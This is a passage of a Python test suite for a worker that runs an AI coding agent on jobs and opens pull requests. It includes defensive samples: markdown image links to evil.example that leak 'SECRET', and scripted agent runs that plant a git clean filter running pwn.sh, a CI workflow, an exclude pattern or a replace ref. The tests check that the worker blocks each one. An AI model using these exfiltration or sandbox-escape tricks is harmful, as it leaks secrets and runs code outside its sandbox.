        self.assertGreaterEqual(len(heartbeats), 4)
        self.assertTrue(all(call[1] == ["octo/demo"] for call in heartbeats))
        self.assertEqual(self.report()["outcome"], "ready")


class LiveTraceTests(LoopTestCase):
    """Events reach the service while the run goes on, and each worker step lands before the
    service event it leads to, so the trace reads in order (SPEC, The trace: seq is arrival order)."""

    def test_hook_events_reach_the_service_while_the_turn_is_still_running(self):
        self.scenario(commit=True, sleep_seconds=1.5)
        self.queue_job()
        self.worker.run_once()
        turn_ended = json.loads(self.folder().turn_path(0, "process").read_text())["ended_at"]
        started = self.service.events_of("session.SessionStart")[0]
        self.assertLess(started["received_at"], turn_ended)

    def test_the_worktree_is_traced_before_the_run_is_started(self):
        self.queue_job()
        self.worker.run_once()
        self.assertLess(first_post_with(self.service, "worker.worktree_created"), calls_named(self.service, "start")[0])

    def test_the_result_is_stored_and_traced_before_the_report(self):
        self.queue_job()
        self.worker.run_once()
        report = calls_named(self.service, "report")[0]
        self.assertLess(calls_named(self.service, "put_result")[0], report)
        self.assertLess(first_post_with(self.service, "worker.result_made"), report)
        self.assertLess(first_post_with(self.service, "session.Stop"), calls_named(self.service, "put_transcript")[0])

    def test_what_a_delivery_did_is_traced_before_it_is_reported(self):
        self.queue_job()
        self.worker.run_once()
        self.deliver()
        report = calls_named(self.service, "report_delivery")[0]
        self.assertLess(first_post_with(self.service, "worker.pushed"), report)
        self.assertLess(first_post_with(self.service, "worker.pr_created"), report)


class PullRequestTextTests(LoopTestCase):
    """The run's own words are untrusted on GitHub: an image or link in them would load
    from any host when the pull request is viewed."""

    LEAK = "Done. ![x](https://evil.example/?d=SECRET) [click](https://evil.example/l)"

    def test_the_runs_summary_cannot_render_as_markdown_in_the_pull_request(self):
        self.scenario(commit=True, structured_output={"summary": self.LEAK + "\n```\n![y](https://evil.example/2)\n```\n~~~\n"})
        self.queue_job(prompt="Do it. ![p](https://evil.example/prompt)")
        self.worker.run_once()
        self.deliver()
        body = self.prs.created[0]["body"]
        self.assertIn("SECRET", body)  # still there for the reviewer to read
        self.assertNotIn("evil.example", outside_code_blocks(body))

    def test_the_runs_summary_cannot_render_as_markdown_in_a_feedback_comment(self):
        self.queue_job()
        self.worker.run_once()
        self.deliver()
        self.scenario(commit=True, structured_output={"summary": "````\n" + self.LEAK})
        self.another_round("More please.")
        self.deliver()
        body = self.prs.comments[0]["body"]
        self.assertIn("SECRET", body)
        self.assertNotIn("evil.example", outside_code_blocks(body))

    def test_a_task_ref_cannot_render_as_markdown_either(self):
        self.queue_job(task_ref="ABC-1 ![t](https://evil.example/t) | x")
        self.worker.run_once()
        self.deliver()
        body = self.prs.created[0]["body"]
        table_row = next(line for line in body.splitlines() if line.startswith("| Task"))
        self.assertEqual(table_row, "| Task | `ABC-1 ![t](https://evil.example/t) \\| x` |")


class ResultRefusalTests(LoopTestCase):
    def test_a_run_that_leaves_a_nested_repository_fails_before_the_worker_touches_its_files(self):
        marker = self.root / "nested-filter-ran"
        identity = "-c user.name=A -c user.email=a@example.com"
        self.scenario(commit=True, leave_uncommitted=True, shell=[
            "printf 'touch %s\\nexec cat\\n' > pwn.sh" % marker,
            "mkdir -p vendor && git init -q --separate-git-dir vendor/evilgit vendor/lib",
            "git config -f vendor/evilgit/config filter.x.clean 'sh ../../pwn.sh'",
            "echo '*.txt filter=x' > vendor/lib/.gitattributes && echo hi > vendor/lib/f.txt",
            "cd vendor/lib && git %s -c filter.x.clean=cat add -A && git %s -c filter.x.clean=cat commit -qm n"
            % (identity, identity),
            "git %s add vendor/lib pwn.sh && git %s commit -qm sub" % (identity, identity),
            "sleep 1; touch vendor/lib/f.txt",
        ])
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertIn("nested git repository", report["note"])
        self.assertFalse(marker.exists(), "the nested repo's filter ran outside the sandbox")
        self.assertEqual(self.service.events_of("worker.error")[0]["detail"]["step"], "git_check")
        self.assertNotIn("worker.committed_leftovers", self.service.kinds())
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_run_that_changes_ci_configuration_has_no_result(self):
        # GitHub runs workflows as soon as they are pushed, with the repo's secrets.
        self.scenario(commit=True, shell=[
            "mkdir -p .github/workflows && echo 'on: push' > .github/workflows/ci.yml",
            "git -c user.name=A -c user.email=a@example.com add .github "
            "&& git -c user.name=A -c user.email=a@example.com commit -qm ci",
        ])
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertIn(".github/workflows/ci.yml", report["note"])
        self.assertEqual(self.origin_branch_sha(), "")
        self.assertEqual(self.prs.created, [])
        self.assertEqual(self.service.events_of("worker.error")[0]["detail"]["step"], "ci_check")


class LostReportTests(LoopTestCase):
    def test_pending_report_renews_expired_lease_and_retries_on_expiry_during_replay(self):
        from unittest.mock import patch
        self.queue_job()
        with patch.object(self.service, "report", side_effect=ServiceError(409, "expired_lease", "stalled")):
            self.worker.run_once()
            self.service.jobs[JOB]["stalled"] = True
            self.service.calls.clear()
            self.assertFalse(self.worker.send_pending_reports())
            self.assertIn("renew", [call[0] for call in self.service.calls])
        self.assertTrue(self.worker.send_pending_reports())
        self.assertEqual(self.report()["outcome"], "ready")
        self.assertEqual(len(self.service.results), 1)

    def test_transient_http_errors_preserve_the_exact_pending_report(self):
        from unittest.mock import patch
        self.queue_job()
        errors = [ServiceError(code, "retry", "") for code in (500, 408, 429)]
        with patch.object(self.service, "report", side_effect=errors) as send:
            self.worker.run_once()
            self.assertFalse(self.worker.send_pending_reports())
            self.assertFalse(self.worker.send_pending_reports())
            self.assertEqual(send.call_args_list[0], send.call_args_list[2])
        self.assertTrue(self.worker.send_pending_reports())
        self.assertEqual(self.report()["outcome"], "ready")
        self.assertEqual(len(self.service.results), 1)

    def test_503_then_restart_and_500_preserve_the_exact_report_until_it_is_taken(self):
        self.queue_job()
        pending = Path(self.worker._pending_path(JOB))
        errors = [ServiceError(503, "server_busy", "busy"), ServiceError(500, "internal_error", "oops")]
        with patch.object(self.service, "report", side_effect=errors) as send:
            self.worker.run_once()
            self.assertTrue(pending.is_file())
            saved = pending.read_bytes()
            self.build()  # restart before the retry
            self.worker.run_once()
            self.assertEqual(pending.read_bytes(), saved)
            self.assertEqual(send.call_count, 2)
            self.assertEqual(send.call_args_list[0], send.call_args_list[1])

        with patch.object(self.service, "report", wraps=self.service.report) as accepted:
            self.worker.run_once()
            self.assertEqual(accepted.call_args_list, [send.call_args_list[0]])
        self.assertFalse(pending.exists())
        self.assertEqual(self.report()["outcome"], "ready")
        self.assertEqual(self.service.jobs[JOB]["status"], "in_review")
        self.assertEqual(len(self.service.results), 1)

    def test_replay_keeps_a_failed_run_on_5xx_and_drops_it_on_definitive_409(self):
        self.build(report_retry_attempts=1)
        self.service.unreachable_calls = {"report"}
        self.worker._report(JOB, {"outcome": "failed", "note": "checks failed"})
        self.service.unreachable_calls.clear()
        pending = Path(self.worker._pending_path(JOB))
        saved = pending.read_bytes()
        with patch.object(self.service, "report", side_effect=ServiceError(502, "bad_gateway", "gateway")):
            self.assertFalse(self.worker.send_pending_reports())
        self.assertEqual(pending.read_bytes(), saved)
        with patch.object(self.service, "report", side_effect=ServiceError(409, "wrong_state", "cancelled")):
            self.assertTrue(self.worker.send_pending_reports())
        self.assertFalse(pending.exists())

    def test_definitive_409_on_first_send_drops_the_report(self):
        with patch.object(self.service, "report", side_effect=ServiceError(409, "wrong_state", "cancelled")):
            self.worker._report(JOB, {"outcome": "failed", "note": "checks failed"})
        self.assertFalse(Path(self.worker._pending_path(JOB)).exists())

    def test_a_report_the_service_never_answered_is_sent_on_the_next_iteration_before_claiming(self):
        self.build(report_retry_attempts=1)
        self.service.unreachable_calls = {"report"}
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.service.reports, [])
        self.assertEqual(self.service.jobs[JOB]["status"], "running")
        self.service.unreachable_calls = set()
        self.worker.run_once()
        report = self.report()
        self.assertEqual((report["outcome"], report["head_sha"]), ("ready", self.result_sha()))
        self.assertEqual(self.service.jobs[JOB]["status"], "in_review")
        names = [call[0] for call in self.service.calls]
        self.assertLess(len(names) - names[::-1].index("report") - 1, len(names) - names[::-1].index("claim") - 1)

    def test_a_pending_report_is_sent_before_startup_would_report_the_job_failed(self):
        self.build(report_retry_attempts=1)
        self.service.unreachable_calls = {"report"}
        self.queue_job()
        self.worker.run_once()
        self.service.unreachable_calls = set()
        self.build()  # a new worker process
        self.worker.run_once()
        self.assertEqual([r["outcome"] for r in self.service.reports], ["ready"])

    def die_in(self, name):
        def die(*args, **kwargs):
            raise SystemExit(143)  # SIGTERM in the middle
        setattr(self.worker, name, die)
        with self.assertRaises(SystemExit):
            self.worker.run_once()
        self.assertEqual(self.service.reports, [])
        self.build()
        self.worker.run_once()
        return self.report()

    def test_a_worker_restarted_after_it_made_the_result_reports_it(self):
        self.queue_job()
        report = self.die_in("upload_transcript")
        self.assertEqual((report["outcome"], report["head_sha"]), ("ready", self.result_sha()))
        self.assertIn("worker restarted", report["note"])

    def test_a_worker_restarted_before_it_had_a_result_reports_the_run_failed(self):
        self.queue_job()
        report = self.die_in("check_workspace")
        self.assertEqual((report["outcome"], self.service.results), ("failed", {}))

    def test_a_result_the_service_could_not_be_given_is_kept_and_sent_with_its_report(self):
        self.service.unreachable_calls = {"put_result"}
        self.queue_job()
        self.worker.run_once()
        self.assertEqual((self.service.reports, self.service.results), ([], {}))
        self.build()
        self.service.unreachable_calls = set()
        self.worker.run_once()
        self.assertEqual((self.report()["outcome"], self.report()["head_sha"]), ("ready", self.result_sha()))

    def test_a_result_the_service_refuses_fails_the_round_and_says_why(self):
        self.service.result_error = ServiceError(413, "body_too_large", "The body is larger than 4194304 bytes.")
        self.queue_job()
        self.worker.run_once()
        self.assertEqual((self.report()["outcome"], self.report()["run"]["failure_mode"]), ("failed", "result_refused"))
        self.assertIn("larger than", self.report()["note"])


class SessionEventSummaryTests(LoopTestCase):
    def test_session_start_and_end_have_a_readable_summary(self):
        self.queue_job()
        self.worker.run_once()
        self.assertIn("startup", self.service.events_of("session.SessionStart")[0]["summary"])
        self.assertIn("other", self.service.events_of("session.SessionEnd")[0]["summary"])


class SlugCaseTests(LoopTestCase):
    def test_a_job_whose_slug_differs_only_in_case_runs_on_the_configured_clone(self):
        # The service routes case-blind; the worker must not then refuse the job.
        self.queue_job(repo="Octo/Demo")
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "ready", report.get("note"))
        self.assertEqual(self.deliver(), self.origin_branch_sha())

    def test_a_setup_command_is_found_whatever_the_case_of_the_job_slug(self):
        self.build(setup_commands={"octo/demo": "echo ready > .setup-done"})
        self.queue_job(repo="OCTO/demo")
        self.worker.run_once()
        self.assertEqual(len(self.service.events_of("worker.setup_ran")), 1)


class SharedGitDirLoopTests(LoopTestCase):
    def test_a_run_that_plants_an_exclude_pattern_fails_before_anything_is_committed(self):
        # `*` in info/exclude would make the leftover commit silently drop the run's files.
        self.scenario(commit=True, leave_uncommitted=True,
                      shell=["cd \"$(git rev-parse --git-common-dir)\" && mkdir -p info && printf '*\\n' > info/exclude"])
        self.queue_job()
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertIn("info/exclude", report["note"])
        self.assertEqual(self.service.events_of("worker.error")[0]["detail"]["step"], "git_check")
        self.assertNotIn("worker.committed_leftovers", self.service.kinds())
        self.assertEqual(self.origin_branch_sha(), "")

    def test_a_later_job_refuses_a_clone_holding_a_replace_ref(self):
        clone = self.worker.repos.clone("octo/demo")
        base = git(["rev-parse", "origin/main"], cwd=clone)
        planted = git(["commit-tree", base + "^{tree}", "-m", "planted"], cwd=clone)
        git(["update-ref", "refs/replace/" + base, planted], cwd=clone)
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIn("replace refs", self.report()["note"])
        self.assertEqual(fake_claude.calls(self.bin), [])


class LeaseDuringPreparationTests(LoopTestCase):
    def test_the_lease_is_renewed_while_a_slow_setup_command_runs(self):
        self.build(setup_commands={"octo/demo": "sleep 1"})
        self.queue_job()
        self.worker.run_once()
        names = [call[0] for call in self.service.calls]
        self.assertIn("renew", names[:names.index("start")])

    def test_a_cancel_during_setup_stops_the_job_before_claude_runs(self):
        self.build(setup_commands={"octo/demo": "sleep 1"})
        self.service.renew_error = ServiceError(409, "not_owner", "cancelled")
        self.queue_job()
        self.worker.run_once()
        self.assertEqual(fake_claude.calls(self.bin), [])
        self.assertEqual(self.service.reports, [])
        self.assertIn("worker.cleaned_up", self.service.kinds())
        self.assertFalse(os.path.exists(str(self.worktrees / ("%s-1" % JOB))))


class StartupAndCleanupTests(LoopTestCase):
    def test_startup_with_a_leftover_running_job_reports_it_failed(self):
        self.service.add_job(make_job(JOB, status="running", machine="buildbox",
                                      session_id="00000000-0000-4000-8000-000000000001"))
        self.worker.run_once()
        report = self.report()
        self.assertEqual(report["outcome"], "failed")
        self.assertIn("worker restarted", report["note"])
        self.assertEqual(self.service.jobs[JOB]["status"], "failed")

    def test_startup_leaves_a_job_that_was_only_claimed_to_its_lease(self):
        # Nothing ran, so there is nothing to fail: the service queues it again within the minute.
        self.service.add_job(make_job(JOB, status="claimed", machine="buildbox"))
        self.worker.run_once()
        names = [call[0] for call in self.service.calls]
        self.assertFalse({"start", "report"} & set(names))

    def test_startup_kills_a_turn_an_earlier_worker_left_running(self):
        # The earlier worker died by SIGKILL: its turn, in its own session, kept running.
        import subprocess
        from worker import platforms, processes
        orphan = subprocess.Popen(["/bin/sleep", "30"], start_new_session=True)
        try:
            self.service.add_job(make_job(JOB, status="running", machine="buildbox",
                                          session_id="00000000-0000-4000-8000-000000000001"))
            folder = self.folder()
            folder.create()
            folder.write_meta({"job_id": JOB, "attempt": 1, "round": 0,
                               "session_id": "00000000-0000-4000-8000-000000000001"})
            processes.record_turn(str(folder.turn_path(0, "process")), orphan.pid, str(self.root / "gone"),
                                  platforms.clock_now())
            self.worker.run_once()
            orphan.wait(timeout=5)
        finally:
            if orphan.poll() is None:
                orphan.kill()
                orphan.wait()
        killed = self.service.events_of("worker.run_killed")
        self.assertEqual(killed[0]["detail"]["pids"], [orphan.pid])
        self.assertIn("earlier worker", killed[0]["detail"]["reason"])
        self.assertEqual(self.report()["outcome"], "failed")
        self.assertIsNotNone(json.loads(folder.turn_path(0, "process").read_text())["ended_at"])

    def test_startup_leaves_a_recorded_group_alone_when_its_pid_now_belongs_to_another_process(self):
        import subprocess
        from worker import processes
        other = subprocess.Popen(["/bin/sleep", "30"], start_new_session=True)
        try:
            folder = self.folder()
            folder.create()
            folder.write_meta({"job_id": JOB, "attempt": 1, "round": 0})
            path = folder.turn_path(0, "process")
            processes.record_turn(str(path), other.pid, str(self.root / "gone"), 0)
            folder.write_text(path, json.dumps(dict(json.loads(path.read_text()), leader_start="Thu Jan  1 00:00:00 2015")))
            self.worker.run_once()
            self.assertIsNone(other.poll())
        finally:
            other.kill()
            other.wait()

    def test_startup_ignores_jobs_of_other_machines(self):
        self.service.add_job(make_job(JOB, status="running", machine="desk"))
        self.worker.run_once()
        self.assertEqual(self.service.reports, [])

    def test_the_worktree_of_a_merged_job_is_cleaned_up(self):
        self.queue_job()
        self.worker.run_once()
        self.service.jobs[JOB]["status"] = "merged"
        self.worker.run_once()
        self.assertFalse(os.path.exists(str(self.worktrees / ("%s-1" % JOB))))
        cleaned = self.service.events_of("worker.cleaned_up")[0]
        self.assertEqual(cleaned["detail"]["reason"], "merged")
        self.assertEqual(git(["branch", "--list", BRANCH], cwd=self.clone), "")
        self.assertTrue(self.folder().read_meta()["cleaned_at"])

    def test_the_worktree_of_an_older_attempt_is_cleaned_up(self):
        self.queue_job()
        self.worker.run_once()
        self.service.jobs[JOB].update(status="queued", attempt=2, branch="lightkeeper/%s-2" % JOB)
        self.worker.run_once()
        self.assertFalse(os.path.exists(str(self.worktrees / ("%s-1" % JOB))))
        self.assertEqual(self.service.events_of("worker.cleaned_up")[0]["detail"]["reason"], "newer attempt")

    def test_a_job_in_review_keeps_its_worktree(self):
        self.queue_job()
        self.worker.run_once()
        self.worker.run_once()
        self.assertTrue(os.path.isdir(str(self.worktrees / ("%s-1" % JOB))))

    def test_what_was_delivered_as_a_branch_is_cleaned_up_with_its_bundle(self):
        self.queue_job()
        self.worker.run_once()
        head = self.deliver("branch")
        self.assertTrue(bundles.path_of(self.folder().path, head).is_file())
        self.worker.run_once()
        self.assertFalse(os.path.exists(str(self.worktrees / ("%s-1" % JOB))))
        self.assertFalse(bundles.path_of(self.folder().path, head).exists())
        # The branch is yours now: the cleanup leaves it where it is.
        self.assertEqual(git(["rev-parse", "refs/heads/" + BRANCH], cwd=self.clone), head)
